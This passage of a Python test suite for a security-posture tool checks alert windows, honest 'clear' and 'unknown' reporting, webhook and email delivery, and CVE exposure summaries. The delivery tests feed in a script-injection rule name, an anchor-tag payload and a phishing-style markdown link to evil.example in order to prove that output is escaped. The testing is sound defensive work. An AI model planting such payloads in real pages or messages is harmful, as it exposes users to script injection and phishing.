    t4 = m.compute_trend([_snap("2026-08-05", coverage=False), b])
    v = m.evaluate_alerts(t4, b, [RULE_COV])
    check("unreadable coverage makes the rule unevaluable", len(v["unevaluable"]), 1)
    check("...never clear", len(v["clear"]), 0)

    # --- the window: day-over-day by default -----------------------------------------------------
    # The trend layer compares EARLIEST to latest. As an alert window that means a baseline receding
    # a day further into the past on every run, so a one-off regression fires forever and the rule
    # stops describing now.
    ds = ["2026-08-05", "2026-08-06", "2026-08-12", "2026-08-13"]
    # `since` is the SECOND-to-last date, not the last: compute_trend selects dates at or after it, so
    # the window has to open on the earlier of the two endpoints to contain both.
    check("daily window opens on the second-to-last date", m.alert_window_since(ds), "2026-08-12")
    check("full window compares from the beginning", m.alert_window_since(ds, "full"), None)
    check("an explicit --since overrides the default",
          m.alert_window_since(ds, "daily", "2026-08-06"), "2026-08-06")
    check("...and overrides full too", m.alert_window_since(ds, "full", "2026-08-06"), "2026-08-06")
    check("one date cannot form a daily window", m.alert_window_since(["2026-08-05"]), None)
    check("no dates at all is not an error", m.alert_window_since([]), None)

    # The window's real span is stated, because "the last two snapshots" is day-over-day only if a
    # snapshot was taken both days. A weekend asleep makes the same two records three days apart, and
    # a 3-day movement read as a 1-day one is quiet wrongness.
    far = _snap("2026-08-12", failing=("intune",), metrics=[mt("kev-exposed", 1198)])
    v = m.evaluate_alerts(m.compute_trend([_snap("2026-08-05", failing=("intune",),
                                                 metrics=[mt("kev-exposed", 1201)]), far]),
                          far, [RULE_KEV])
    check("a non-consecutive window reports its true span", v["window"]["days"], 7)
    check("...and flags that it is not consecutive", v["window"]["consecutive"], False)
    check("...saying no snapshot was taken between", "no snapshot" in v["window"]["note"], True)
    check("...and the rendered header names the gap",
          "7 days — no snapshot in between" in m.render_alerts(v), True)
    adj = _snap("2026-08-06", failing=("intune",), metrics=[mt("kev-exposed", 1198)])
    v = m.evaluate_alerts(m.compute_trend([_snap("2026-08-05", failing=("intune",),
                                                metrics=[mt("kev-exposed", 1201)]), adj]),
                          adj, [RULE_KEV])
    check("a genuine day-over-day window says so", v["window"]["days"], 1)
    check("...and is not flagged as a gap", "consecutive" in v["window"], False)
    check("...rendering as day over day", "(day over day)" in m.render_alerts(v), True)
    # A multi-date window must NOT claim "no snapshot in between" -- there are intermediate ones.
    wide = m.compute_trend([_snap("2026-08-05", failing=("intune",), metrics=[mt("kev-exposed", 1201)]),
                            _snap("2026-08-08", failing=("intune",), metrics=[mt("kev-exposed", 1200)]),
                            far])
    v = m.evaluate_alerts(wide, far, [RULE_KEV])
    check("a multi-snapshot window does not claim nothing is in between",
          v["window"].get("consecutive"), None)
    check("...and renders the snapshot count instead",
          "3 snapshots" in m.render_alerts(v), True)

    # --- `clear` must never be readable as "healthy" ---------------------------------------------
    # Day-over-day makes this load-bearing: a connector failing for a fortnight produces NO CHANGE, so
    # the rule is legitimately clear. If clear were reported bare, "nothing failed since yesterday"
    # would read as "no connectors are failing" -- the same reassuring wrong answer, relocated from
    # the unevaluable case to the clear one.
    s1 = _snap("2026-08-12", failing=("intune", "checkpoint"), metrics=[mt("kev-exposed", 1198)])
    s2 = _snap("2026-08-13", failing=("intune", "checkpoint"), metrics=[mt("kev-exposed", 1197)])
    v = m.evaluate_alerts(m.compute_trend([s1, s2]), s2, [RULE_COV])
    check("a long-standing failure produces no change", len(v["firing"]), 0)
    check("...so the rule is clear", len(v["clear"]), 1)
    check("...but clear carries the standing failures",
          v["clear"][0]["stillFailing"], ["checkpoint", "intune"])
    check("...and says STILL failing in words",
          "STILL" in v["clear"][0]["message"], True)
    check("...naming them", "checkpoint" in v["clear"][0]["message"], True)
    check("...and explaining the rule watches for change",
          "watches for change" in v["clear"][0]["message"], True)
    check("...so the rendered row cannot be read as healthy",
          "STILL" in m.render_alerts(v), True)
    # Genuinely nothing failing -- the only case allowed to say so.
    h1 = _snap("2026-08-12", failing=(), metrics=[mt("kev-exposed", 1198)])
    h2 = _snap("2026-08-13", failing=(), metrics=[mt("kev-exposed", 1197)])
    v = m.evaluate_alerts(m.compute_trend([h1, h2]), h2, [RULE_COV])
    check("with nothing failing, clear may say so",
          "none are failing now" in v["clear"][0]["message"], True)
    check("...and lists no standing failures", v["clear"][0]["stillFailing"], [])
    # A firing verdict carries the standing total too: "1 newly failed" and "9 failing" are different
    # facts and the second is the one that sizes the problem.
    s3 = _snap("2026-08-13", failing=("intune", "checkpoint", "okta"),
               metrics=[mt("kev-exposed", 1197)])
    v = m.evaluate_alerts(m.compute_trend([s1, s3]), s3, [RULE_COV])
    check("a firing verdict states the standing total too",
          "3 connectors are failing in total" in v["firing"][0]["message"], True)
    # If the standing count is unreadable, clear must not assert that none are failing.
    v = m.evaluate_alerts(m.compute_trend([h1, h2]), {"stackDate": "2026-08-13"}, [RULE_COV])
    # Check the AFFIRMATIVE phrasing, not the bare substring: "none are failing" also occurs inside
    # the disclaimer ("...not a statement that none are failing"), so matching it alone proves nothing.
    check("an unreadable standing count is not reported as none failing",
          "and none are failing now" in v["clear"][0]["message"], False)
    check("...saying so explicitly", "not a statement" in v["clear"][0]["message"], True)

    # --- above / below ---------------------------------------------------------------------------
    # These read the LATEST snapshot, so they answer from the first snapshot on -- history is only
    # needed for comparisons. Making a known present value unevaluable would be wrong.
    v = m.evaluate_alerts(one, _snap("2026-08-05", metrics=[mt("kev-exposed", 1600)]), [RULE_KEV])
    check("an absolute threshold works with only one snapshot", len(v["firing"]), 1)
    check("...reporting the observed value", v["firing"][0]["observed"], 1600)
    v = m.evaluate_alerts(t, b, [RULE_KEV])
    check("under the threshold is clear", len(v["clear"]), 1)
    check("...and a clear row still carries a message", bool(v["clear"][0].get("message")), True)
    check("below fires when under",
          len(m.evaluate_alerts(t, b, [{"name": "floor", "condition": "below",
                                        "metric": "kev-exposed", "value": 1500}])["firing"]), 1)

    # A metric that stopped resolving is UNKNOWN, never 0. A zero would clear an `above` rule and
    # fire a `below` one -- both confidently wrong, and the `above` case reads as good news.
    broke = _snap("2026-08-12", metrics=[mt("kev-exposed", ok=False, error="HTTP 403")])
    v = m.evaluate_alerts(m.compute_trend([a, broke]), broke, [RULE_KEV])
    check("a metric that stopped resolving is unevaluable", len(v["unevaluable"]), 1)
    check("...not treated as zero", len(v["clear"]) + len(v["firing"]), 0)
    check("...and the reason names it as unknown rather than zero",
          "unknown rather than zero" in v["unevaluable"][0]["reason"], True)
    v = m.evaluate_alerts(m.compute_trend([a, broke]), broke,
                          [{"name": "floor", "condition": "below",
                            "metric": "kev-exposed", "value": 1500}])
    check("...and a `below` rule does not fire on the same absence", len(v["firing"]), 0)

    # A metric never captured at all is unevaluable, for the same reason: no backfill exists.
    nom = _snap("2026-08-12", metrics=[mt("kev-exposed", 1198)])
    v = m.evaluate_alerts(m.compute_trend([a, nom]), nom,
                         [{"name": "crit", "condition": "above",
                           "metric": "kev-critical", "value": 25}])
    check("a metric absent from the snapshot is unevaluable", len(v["unevaluable"]), 1)
    check("...and says there is no backfill",
          "backfill" in v["unevaluable"][0]["reason"], True)

    # --- exit-code matrix ------------------------------------------------------------------------
    both = m.evaluate_alerts(m.compute_trend([a, b]), broke, [RULE_COV, RULE_KEV])
    check("firing + unevaluable ORs both bits", both["exitCode"],
          m.ALERT_EXIT_FIRING | m.ALERT_EXIT_UNEVALUABLE)
    check("...which is 12, distinct from die()'s 1 and 2", both["exitCode"], 12)
    allclear = m.evaluate_alerts(m.compute_trend([b, _snap("2026-08-19", failing=("intune",),
                                                          metrics=[mt("kev-exposed", 1100)])]),
                                _snap("2026-08-19", metrics=[mt("kev-exposed", 1100)]),
                                [RULE_COV, RULE_KEV])
    check("everything evaluated and nothing firing exits 0", allclear["exitCode"], 0)
    check("...and only then does the headline say all clear",
          "all clear" in m.render_alerts(allclear).lower(), True)

    # --- rule validation ------------------------------------------------------------------------
    check("a rule on an untracked metric is refused at add time",
          m.add_alert("x", "above", metric="nope", value=1)[1] is not None, True)
    check("...explaining it could never fire",
          "never fire" in (m.add_alert("x", "above", metric="nope", value=1)[1] or ""), True)
    check("above with no threshold is refused",
          m.add_alert("x", "above", metric="kev-exposed")[1] is not None, True)
    check("an unknown condition is refused",
          m.add_alert("x", "sideways", metric="kev-exposed", value=1)[1] is not None, True)
    rec, problem = m.add_alert("conn", "coverage-regressed")
    check("a valid rule saves", (problem, rec["condition"]), (None, "coverage-regressed"))
    check("...and round-trips through the file", [r["name"] for r in m.load_alerts()], ["conn"])
    # A rule stored against a metric that is later deleted must report, not silently never fire.
    m.save_alerts([{"name": "orphan", "condition": "above", "metric": "deleted-metric", "value": 5}])
    v = m.evaluate_alerts(m.compute_trend([a, b]), b, m.load_alerts())
    check("a rule orphaned by a deleted metric is unevaluable", len(v["unevaluable"]), 1)
    check("...never clear", len(v["clear"]), 0)

    # An unreadable rules file is NOT "no rules configured" -- the operator would go define rules
    # that already exist while the real fault went unmentioned.
    with open(m._alerts_path(), "w", encoding="utf-8") as f:
        f.write("{ this is not json")
    raised = ""
    try:
        m.load_alerts()
    except RuntimeError as e:
        raised = str(e)
    check("a corrupt rules file raises rather than reporting zero rules", bool(raised), True)
    check("...saying no rule was evaluated", "No rule was evaluated" in raised, True)
    os.remove(m._alerts_path())
    check("...while a genuinely absent file is simply no rules", m.load_alerts(), [])

    # `alerts eval` (everything above this point) must never touch the state file -- only
    # `alerts notify` (below) reads and writes it, so evaluation semantics can't be changed by
    # whether delivery happens to be configured.
    check("the alert state file path is reserved",
          m._alertstate_path().endswith("alertstate.s.example.json"), True)
    check("...and `eval` alone does not write it", os.path.exists(m._alertstate_path()), False)


def test_alerts_notify(m, monkeypatch, tmp_path):
    """Alert delivery (Slack/Teams/email), still dormant/CLI-only.

    The load-bearing property here is the same shape as the MVP's: on-change delivery must not become
    suppression. `render_alerts_*` always lists every current rule; `update_alertstate` only decides
    whether that message is worth sending. And the transport calls must stay structurally independent
    of `call()` -- no Authorization header, no Meridian token anywhere near a third-party webhook."""
    tmp = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))

    def mkv(firing=(), clear=(), unevaluable=(), stack_date="2026-08-19"):
        return {"summary": {"rules": len(firing) + len(clear) + len(unevaluable),
                            "firing": len(firing), "clear": len(clear), "unevaluable": len(unevaluable)},
               "firing": [{"rule": n, "condition": "above", "message": "%s is high" % n} for n in firing],
               "clear": [{"rule": n, "condition": "above", "message": "%s is fine" % n} for n in clear],
               "unevaluable": [{"rule": n, "condition": "above", "reason": "no data"} for n in unevaluable],
               "exitCode": (4 if firing else 0) | (8 if unevaluable else 0),
               "stack": "s.example", "stackDate": stack_date}

    # --- change detection -----------------------------------------------------------------------
    v1 = mkv(firing=["kev"], clear=["conn"])
    state1, changes1 = m.update_alertstate(None, v1, "2026-08-17")
    check("a first-ever run treats every current rule as a change", len(changes1), 2)
    check("...recording where each came from", {c["from"] for c in changes1}, {None})
    check("...and where each landed",
          {c["rule"]: c["to"] for c in changes1}, {"kev": "firing", "conn": "clear"})
    check("...and the state records both rules' verdicts",
          {n: r["lastVerdict"] for n, r in state1["rules"].items()}, {"kev": "firing", "conn": "clear"})

    # Same verdicts again: no change.
    v2 = mkv(firing=["kev"], clear=["conn"])
    state2, changes2 = m.update_alertstate(state1, v2, "2026-08-18")
    check("an unchanged verdict is not a change", changes2, [])
    check("...but lastSeen still advances", state2["rules"]["kev"]["lastSeen"], "2026-08-18")
    check("...while firstSeen does not, since the verdict didn't change",
          state2["rules"]["kev"]["firstSeen"], "2026-08-17")

    # A rule resolving (firing -> clear) IS a change, and so is one going unevaluable.
    v3 = mkv(clear=["kev", "conn"])
    _, changes3 = m.update_alertstate(state2, v3, "2026-08-19")
    check("a rule resolving is a change", {c["rule"] for c in changes3}, {"kev"})
    check("...reporting the transition", changes3[0], {"rule": "kev", "from": "firing", "to": "clear"})
    v4 = mkv(unevaluable=["kev"], clear=["conn"])
    _, changes4 = m.update_alertstate(state2, v4, "2026-08-19")
    check("a rule going unevaluable is a change", {c["rule"] for c in changes4}, {"kev"})

    # A rule removed entirely (renamed or `alerts rm`) is also surfaced, not silently dropped.
    v5 = mkv(clear=["conn"])
    _, changes5 = m.update_alertstate(state2, v5, "2026-08-19")
    check("a removed rule is reported, not silently dropped",
          [c for c in changes5 if c["rule"] == "kev" and c["to"] is None], changes5)

    # --- state file round trip -------------------------------------------------------------------
    check("no state file yet", m.load_alertstate(), None)
    m.save_alertstate(state1)
    check("it round-trips", m.load_alertstate()["rules"]["kev"]["lastVerdict"], "firing")
    with open(m._alertstate_path(), "w", encoding="utf-8") as f:
        f.write("{ not json")
    raised = ""
    try:
        m.load_alertstate()
    except RuntimeError as e:
        raised = str(e)
    check("a corrupt state file raises rather than silently resetting", bool(raised), True)
    os.remove(m._alertstate_path())

    # --- renderers: escaping and shape -----------------------------------------------------------
    # Rule/message text can carry customer environment data (a connector name), so the HTML target
    # must escape it -- this file has already shipped the unescaped-customer-data bug once.
    nasty = mkv(firing=["<script>alert(1)</script> & Co"])
    subject, text, html = m.render_alerts_email(nasty)
    check("email HTML escapes a hostile rule name", "<script>" in html, False)
    check("...but the plain-text body is untouched (it isn't rendered as markup)",
          "<script>" in text, True)
    check("the subject names the stack", "s.example" in subject, True)
    slack_payload = m.render_alerts_slack(nasty)
    check("slack payload is one text field with link and media previews off",
          (set(slack_payload), slack_payload.get("unfurl_links"), slack_payload.get("unfurl_media")),
          ({"text", "unfurl_links", "unfurl_media"}, False, False))
    # The Workflows template posts each entry of `attachments` as a card; a body without them is
    # accepted with HTTP 202 and posts nothing, which is what the old {title, text} shape did.
    teams_payload = m.render_alerts_teams(nasty)
    att = (teams_payload.get("attachments") or [{}])[0]
    card = att.get("content") or {}
    check("teams payload is a message with one Adaptive Card attachment",
          (teams_payload.get("type"), len(teams_payload.get("attachments") or []),
           att.get("contentType"), card.get("type")),
          ("message", 1, "application/vnd.microsoft.card.adaptive", "AdaptiveCard"))
    card_text = " ".join(b.get("text", "") for b in card.get("body") or [])
    check("...whose card carries the rule", "&amp; Co" in card_text or "& Co" in card_text, True)
    check("...with a top-level text fallback for a flow that reads that field",
          "& Co" in teams_payload.get("text", ""), True)
    linky = m.render_alerts_teams(mkv(firing=["[Reset your password](https://evil.example/x)"]))
    check("a markdown link in customer text does not form a link",
          "](" in json.dumps(linky["attachments"][0]["content"]), False)
    check("...and the payload fits Teams' 28 KB message limit", len(json.dumps(teams_payload)) < 28000, True)

    # --- env-var-only config resolution -----------------------------------------------------------
    with monkeypatch.context() as mp:
        for k in list(os.environ):
            if k.startswith("MERIDIAN_ALERT_"):
                mp.delenv(k)
        check("no env vars means nothing configured",
              m.notify_configs(), {"slack": None, "teams": None, "email": None})
        mp.setenv("MERIDIAN_ALERT_SLACK_WEBHOOK", "https://hooks.example/slack")
        check("slack resolves from its one env var",
              m._notify_target_config("slack"), {"webhook": "https://hooks.example/slack"})
        mp.setenv("MERIDIAN_ALERT_EMAIL_SMTP_HOST", "smtp.example")
        check("email needs BOTH host and to", m._notify_target_config("email"), None)
        mp.setenv("MERIDIAN_ALERT_EMAIL_TO", "soc@example.com")
        cfg = m._notify_target_config("email")
        check("email resolves once both are set", cfg["host"], "smtp.example")
        check("...defaulting from to the first recipient", cfg["from"], "soc@example.com")
        check("...defaulting the port to 587", cfg["port"], 587)
        check("...defaulting starttls to on", cfg["starttls"], True)
        mp.setenv("MERIDIAN_ALERT_EMAIL_STARTTLS", "0")
        check("...unless explicitly disabled",
              m._notify_target_config("email")["starttls"], False)

    # --- transport: structurally independent of call() --------------------------------------------
    import urllib.request
    captured = {}

    class FakeResp:
        status = 200
        def read(self): return b"ok"
        def __enter__(self): return self
        def __exit__(self, *a): return False

    def fake_urlopen(req, timeout=None, context=None):
        captured["url"] = req.full_url
        captured["headers"] = dict(req.header_items())
        captured["body"] = req.data
        return FakeResp()

    with monkeypatch.context() as mp:
        mp.setattr(urllib.request, "urlopen", fake_urlopen)
        status, body = m._post_webhook("https://hooks.example/slack", {"text": "hi"})
    check("webhook post reaches the given url", captured["url"], "https://hooks.example/slack")
    check("...as JSON", json.loads(captured["body"]), {"text": "hi"})
    check("...with no Authorization header (never the Meridian token)",
          "Authorization" in captured["headers"], False)
    check("...and returns the response", (status, body), (200, "ok"))

    class FakeSMTP:
        sent = []
        def __init__(self, host, port, timeout=None):
            self.host, self.port = host, port
        def __enter__(self): return self
        def __exit__(self, *a): return False
        def starttls(self, context=None): FakeSMTP.sent.append("starttls")
        def login(self, user, password): FakeSMTP.sent.append(("login", user, password))
        def send_message(self, msg): FakeSMTP.sent.append(("sent", str(msg["To"]), str(msg["Subject"])))

    monkeypatch.setattr(m, "_SMTP_CLIENT", FakeSMTP)
    m._send_email({"host": "smtp.example", "port": 587, "from": "a@example.com",
                  "to": ["b@example.com"], "user": None, "password": None, "starttls": True},
                 "subj", "text body", "<p>html body</p>")
    check("email goes out over the injected SMTP client",
          ("sent", "b@example.com", "subj") in FakeSMTP.sent, True)
    check("...using starttls by default", "starttls" in FakeSMTP.sent, True)
    check("...and skips login when no user is configured",
          any(isinstance(x, tuple) and x[0] == "login" for x in FakeSMTP.sent), False)

    # --- deliver_alerts: the on-change gate, end to end --------------------------------------------
    sent_log = []

    def fake_post(url, payload, timeout=10):
        sent_log.append((url, payload))
        return 200, "ok"

    with monkeypatch.context() as mp:
        mp.setattr(m, "_post_webhook", fake_post)
        mp.setenv("MERIDIAN_ALERT_SLACK_WEBHOOK", "https://hooks.example/slack")
        v1 = mkv(firing=["kev"], stack_date="2026-08-17")
        r1 = m.deliver_alerts(v1, targets=("slack", "teams", "email"), stack_date="2026-08-17")
        check("first run sends (nothing to compare against)", len(sent_log), 1)
        check("...and reports what's configured vs skipped",
              (r1["configured"]["slack"], "teams" in r1["skipped"], "email" in r1["skipped"]),
              (True, True, True))
        sent_log.clear()

        v2 = mkv(firing=["kev"], stack_date="2026-08-18")
        r2 = m.deliver_alerts(v2, targets=("slack",), stack_date="2026-08-18")
        check("an unchanged verdict does not re-send", len(sent_log), 0)
        check("...and says why", "note" in r2 and "nothing sent" in r2["note"], True)

        m.deliver_alerts(v2, targets=("slack",), force=True, stack_date="2026-08-18")
        check("--force resends regardless", len(sent_log), 1)
        sent_log.clear()

        v3 = mkv(clear=["kev"], stack_date="2026-08-19")
        m.deliver_alerts(v3, targets=("slack",), stack_date="2026-08-19")
        check("a resolved rule triggers a real send, not just --force", len(sent_log), 1)

    # One target failing must not cancel or hide the others.
    def raising_post(url, payload, timeout=10):
        if "slack" in url:
            raise RuntimeError("HTTP 500: boom")
        return 200, "ok"

    with monkeypatch.context() as mp:
        mp.setattr(m, "_post_webhook", raising_post)
        mp.setenv("MERIDIAN_ALERT_SLACK_WEBHOOK", "https://hooks.example/slack")
        mp.setenv("MERIDIAN_ALERT_TEAMS_WEBHOOK", "https://hooks.example/teams")
        v4 = mkv(firing=["new-rule"], stack_date="2026-08-20")
        r4 = m.deliver_alerts(v4, targets=("slack", "teams"), stack_date="2026-08-20")
        check("a broken target reports its own error", "boom" in r4["sent"]["slack"]["error"], True)
        check("...without cancelling a working target", r4["sent"]["teams"]["status"], 200)
        check("...and one delivery is enough to record the change", r4["stateSaved"], True)

    # A change that reached nobody stays pending (it used to be saved first and never re-sent).
    attempts = []

    def down_post(url, payload, timeout=10):
        attempts.append(url)
        raise RuntimeError("HTTP 503: down")

    with monkeypatch.context() as mp:
        mp.setattr(m, "_post_webhook", down_post)
        mp.setenv("MERIDIAN_ALERT_SLACK_WEBHOOK", "https://hooks.example/slack")
        v5 = mkv(firing=["outage-rule"], stack_date="2026-08-21")
        r5 = m.deliver_alerts(v5, targets=("slack",), stack_date="2026-08-21")
        check("an undelivered change is not recorded", r5["stateSaved"], False)
        check("...and says it stays pending", "stays pending" in r5.get("note", ""), True)
        mp.setattr(m, "_post_webhook", fake_post)
        sent_log.clear()
        r6 = m.deliver_alerts(v5, targets=("slack",), stack_date="2026-08-21")
        check("...so the next notify sends it", (len(sent_log), r6["changed"], r6["stateSaved"]),
              (1, True, True))

    v7 = mkv(firing=["unconfigured-rule"], stack_date="2026-08-22")
    r7 = m.deliver_alerts(v7, targets=("slack",), stack_date="2026-08-22")
    check("with nothing configured the change stays pending too", r7["stateSaved"], False)

    teams = m.render_alerts_teams(mkv(firing=["<a href=https://x.example>click</a>"]))
    check("Teams top-level text is HTML-escaped",
          ("<a href" in teams["text"], "&lt;a href" in teams["text"]), (False, True))


def test_vuln_detail(m):
    """Per-CVE severity/exploitability in an asset profile (`_vuln_summary` + the asset rules in
    `_derive_insights`).

    KEV membership alone missed a whole class of dangerous host: measured on a live stack, a node
    carrying a CVSS 10.0, 21 unfixable CVEs and 31 in the top 10% of EPSS rendered as a single KEV
    line. The rules below read detail that is already in the fetched record, so none of this costs
    an extra call -- and every count is taken from the FULL list even though the named lists beside
    it are capped, because a cap that silently shrinks a finding is the same class of bug as a
    truncated result set reported as complete.
    """

    # --- _to_float: unknown must stay distinct from zero ------------------------------------------
    check("a parseable score becomes a float", m._to_float("8.8"), 8.8)
    check("a missing score is None, not 0", m._to_float(None), None)
    check("...and so is a garbage score", m._to_float("n/a"), None)
    # The whole reason _to_float exists next to _to_int: an unscored CVE must not sort as harmless.
    check("_to_int would have fabricated a 0 here", m._to_int(None), 0)

    # --- _is_private_ip: under-claim exposure, never invent it -------------------------------------
    for ip in ("10.1.2.3", "172.16.0.1", "172.31.255.254", "192.168.1.1", "127.0.0.1",
               "169.254.1.1", "100.64.0.1", "0.0.0.0", "239.1.1.1"):
        check("%s is not public" % ip, m._is_private_ip(ip), True)
    for ip in ("3.165.255.191", "8.8.8.8", "172.32.0.1", "192.169.0.1", "100.128.0.1"):
        check("%s is public" % ip, m._is_private_ip(ip), False)
    # Anything unrecognisable errs toward "not public" so exposure is never asserted from a guess.
    for junk in ("", None, "not-an-ip", "2001:db8::1", "1.2.3", "1.2.3.4.5", "999.1.1.1"):
        check("unparseable %r is not claimed public" % junk, m._is_private_ip(junk), True)

    # --- _is_top_risk_tier: the word, never a bare digit ------------------------------------------
    check("3-high is the top tier", m._is_top_risk_tier("3-high"), True)
    check("1-low is not", m._is_top_risk_tier("1-low"), False)
    check("2-medium is not", m._is_top_risk_tier("2-medium"), False)
    check("blank is not", m._is_top_risk_tier(None), False)
    # The regression this replaced: `"3" in level` fired on any label merely containing a 3, and
    # said nothing about where that tier sat in the scale (3 of 3 is the top, 3 of 5 is the middle).
    check("a label containing a 3 but no tier word is not the top tier",
          m._is_top_risk_tier("tier-3-of-5-moderate"), False)
    check("critical counts as the top tier", m._is_top_risk_tier("4-critical"), True)

    # --- _vuln_summary: counts from the full list, lists capped, cap disclosed ---------------------
    many = [{"CVE": "CVE-2024-%04d" % i, "Score": 5.0 + (i % 5), "epss_percentile": 0.95,
             "Is_Fixable": 0.0, "Is_KEV": 0.0, "lucidum_vuln_risk": float(i),
             "Name": "x" * 400} for i in range(40)]
    v = m._vuln_summary({"Vuln_List": many, "Count_KEV": 0,
                         "Count_Critical_Severity_Vuln": 2, "Count_High_Severity_Vuln": 38},
                        with_detail=True)
    check("detailTotal is the true count", v["detailTotal"], 40)
    check("detail is capped", len(v["detail"]), m.PROFILE_VULN_DETAIL_MAX)
    check("...and the cap is disclosed", v["detailTruncated"], True)
    check("notFixableCount is the FULL count, not the capped list", v["notFixableCount"], 40)
    check("...while the named list is capped", len(v["notFixable"]), m.PROFILE_VULN_CVES_MAX)
    check("highEpssCount is the full count too", v["highEpssCount"], 40)
    check("detail is ranked worst-first", v["detail"][0]["cve"], "CVE-2024-0039")
    # `Name` runs 300+ characters per CVE on a real stack; 25 of them would dominate the payload.
    check("a 400-char CVE description is truncated",
          (len(v["detail"][0]["name"]) < 250, v["detail"][0]["name"].endswith("...")), (True, True))
    check("maxCvss is the highest score seen", v["maxCvss"], 9.0)
    check("scoredCount counts what actually carried a CVSS", v["scoredCount"], 40)

    # --- the per-CVE array is OFF by default, and that is a context-cost decision -----------------
    # Measured at v2.14.0: `detail` was 8,563 of an asset profile's 12,569 characters and nothing read
    # it -- not _derive_insights, not _profile_html, not the ASCII view, not `compare`. What the rules
    # actually consume is the counts and the named lists, which are always present. The assertions
    # below are the contract that keeps it that way: turning detail off must not change a finding.
    off = m._vuln_summary({"Vuln_List": many, "Count_KEV": 0,
                           "Count_Critical_Severity_Vuln": 2, "Count_High_Severity_Vuln": 38})
    check("detail is omitted by default", "detail" in off, False)
    check("...and so is its cap flag, which would be meaningless", "detailTruncated" in off, False)
    check("...but detailTotal survives, so 'no detail' != 'no CVEs'", off["detailTotal"], 40)
    check("...and the omission is announced, not silent", "--vuln-detail" in off["detailNote"], True)
    for k in ("maxCvss", "scoredCount", "notFixableCount", "notFixable",
              "highEpssCount", "highEpss", "kevCount", "critical", "high"):
        check("%s is present without --vuln-detail" % k, k in off, True)
    check("every rule input is identical with and without detail",
          {k: off[k] for k in off if not k.startswith("detail")},
          {k: v[k] for k in v if not k.startswith("detail")})
    check("...so the findings are byte-identical either way",
          m._derive_insights({"type": "asset", "identity": {}, "risk": {}, "vulnerabilities": off}),
          m._derive_insights({"type": "asset", "identity": {}, "risk": {}, "vulnerabilities": v}))
    # A host with no CVEs at all gets no note -- there is nothing being withheld.
    check("no note when there is no detail to withhold",
          "detailNote" in m._vuln_summary({"Vuln_List": []}), False)

    # An empty Vuln_List is not a zero-risk host -- it is a host with no per-CVE detail.
    empty = m._vuln_summary({"Vuln_List": None, "Count_KEV": 4}, with_detail=True)
    check("no Vuln_List leaves maxCvss unknown, not 0", empty["maxCvss"], None)
    check("...and scoredCount 0", empty["scoredCount"], 0)
    check("...and nothing is claimed unfixable", empty["notFixableCount"], 0)
    check("...and the cap flag is honest", empty["detailTruncated"], False)

    # A CVE with no parseable score must not sort ahead of one that has a score.
    mixed = m._vuln_summary(with_detail=True, x={"Vuln_List": [
        {"CVE": "CVE-A", "Score": None, "epss_percentile": None, "lucidum_vuln_risk": None},
        {"CVE": "CVE-B", "Score": 4.0, "epss_percentile": 0.1, "lucidum_vuln_risk": 10.0}]})
    check("an unscored CVE sorts after a scored one", [d["cve"] for d in mixed["detail"]],
          ["CVE-B", "CVE-A"])

    # --- the asset rules ---------------------------------------------------------------------------
    def insights(vulns=None, ident=None, risk=None):
        return m._derive_insights({
            "type": "asset",
            "identity": dict({"os": "Ubuntu 22.04", "encrypted": 1, "publicIps": []}, **(ident or {})),
            "risk": dict({"level": "1-low", "factors": []}, **(risk or {})),
            "vulnerabilities": vulns or {},
            "associatedUsers": {}})

    f, r = insights({"critical": 18, "high": 112, "maxCvss": 10.0, "scoredCount": 140,
                     "notFixableCount": 21, "notFixable": ["CVE-1", "CVE-2"],
                     "highEpssCount": 31, "highEpss": ["CVE-3"]})
    check("severity counts surface", any("18 critical, 112 high" in x for x in f), True)
    check("...with the max CVSS", any("max CVSS 10.0" in x for x in f), True)
    check("the TRUE unfixable count is stated, not the capped list length",
          any("21 vulnerabilities have no available fix" in x for x in f), True)
    check("...and the capped list is marked as partial", any("CVE-1, CVE-2)" in x for x in f), True)
    check("the true EPSS count is stated", any("31 vulnerabilities sit in the top 10%" in x for x in f), True)
    check("an unfixable CVE gets an upgrade recommendation",
          any("no patch exists" in x for x in r), True)

    # crit/high present but nothing scored: the max is UNKNOWN and must say so, not vanish.
    f, _ = insights({"critical": 0, "high": 3, "maxCvss": None, "scoredCount": 0})
    check("an unreported CVSS is named as unreported", any("no CVSS reported" in x for x in f), True)
    check("...and no CVSS figure is invented", any("max CVSS" in x for x in f), False)

    # Singular grammar -- these strings are read by people (SKILL.md section 4).
    f, _ = insights({"critical": 0, "high": 1, "maxCvss": 8.8, "scoredCount": 1,
                     "notFixableCount": 1, "notFixable": ["CVE-9"],
                     "highEpssCount": 1, "highEpss": ["CVE-9"]})
    check("one vulnerability reads singular", any("1 high severity vulnerability" in x for x in f), True)
    check("...as does the unfixable line", any("1 vulnerability has no available fix" in x for x in f), True)
    check("...and the EPSS line", any("1 vulnerability sits in the top" in x for x in f), True)

    # Public exposure only counts when there is something exploitable to reach.
    f, r = insights({"critical": 1, "high": 0}, ident={"publicIps": ["3.4.5.6"]})
    check("public IP + unpatched criticals is called out",
          any("routable public address (3.4.5.6)" in x for x in f), True)
    check("...and gets a firewall recommendation", any("restrict or firewall" in x for x in r), True)
    f, _ = insights({}, ident={"publicIps": ["3.4.5.6"]})
    check("a public IP with no known vulns is not an exposure finding",
          any("routable public address" in x for x in f), False)

    # Data classification and Meridian's own risk drivers.
    f, _ = insights({}, risk={"dataClass": "Confidential"})
    check("confidential data raises a data-exposure finding",
          any("Confidential-classified data" in x for x in f), True)
    f, _ = insights({}, risk={"factors": ["Threats Detected"]})
    check("a threat driver defers to the endpoint console",
          any("endpoint console" in x for x in f), True)

    # The tier line orients the reader, so it leads -- and quotes Risk_STD only when present.
    f, _ = insights({"kevCount": 3}, risk={"level": "3-high", "ranking": 97.5})
    check("the risk tier leads the findings", f[0], "In the top risk tier (3-high, ranked 97.5 of 100).")
    f, _ = insights({"kevCount": 3}, risk={"level": "3-high", "ranking": None})
    check("...omitting a ranking the stack did not report", f[0], "In the top risk tier (3-high).")
    f, _ = insights({}, risk={"level": "1-low"})
    check("a low-risk clean host still gets an explicit all-clear",
          any("No critical exposure signals" in x for x in f), True)

    # A top-tier record no other rule spoke for. It used to read "In the top risk tier" beside "No
    # immediate action required", two lines of one report that cannot both be meant. The next step
    # is to find out what drives the score, from Meridian's own factors when it reports any.
    no_action = "No immediate action required; continue standard monitoring."
    f, r = insights({}, risk={"level": "3-high"})
    check("top tier with nothing else: the tier is the one finding", f, ["In the top risk tier (3-high)."])
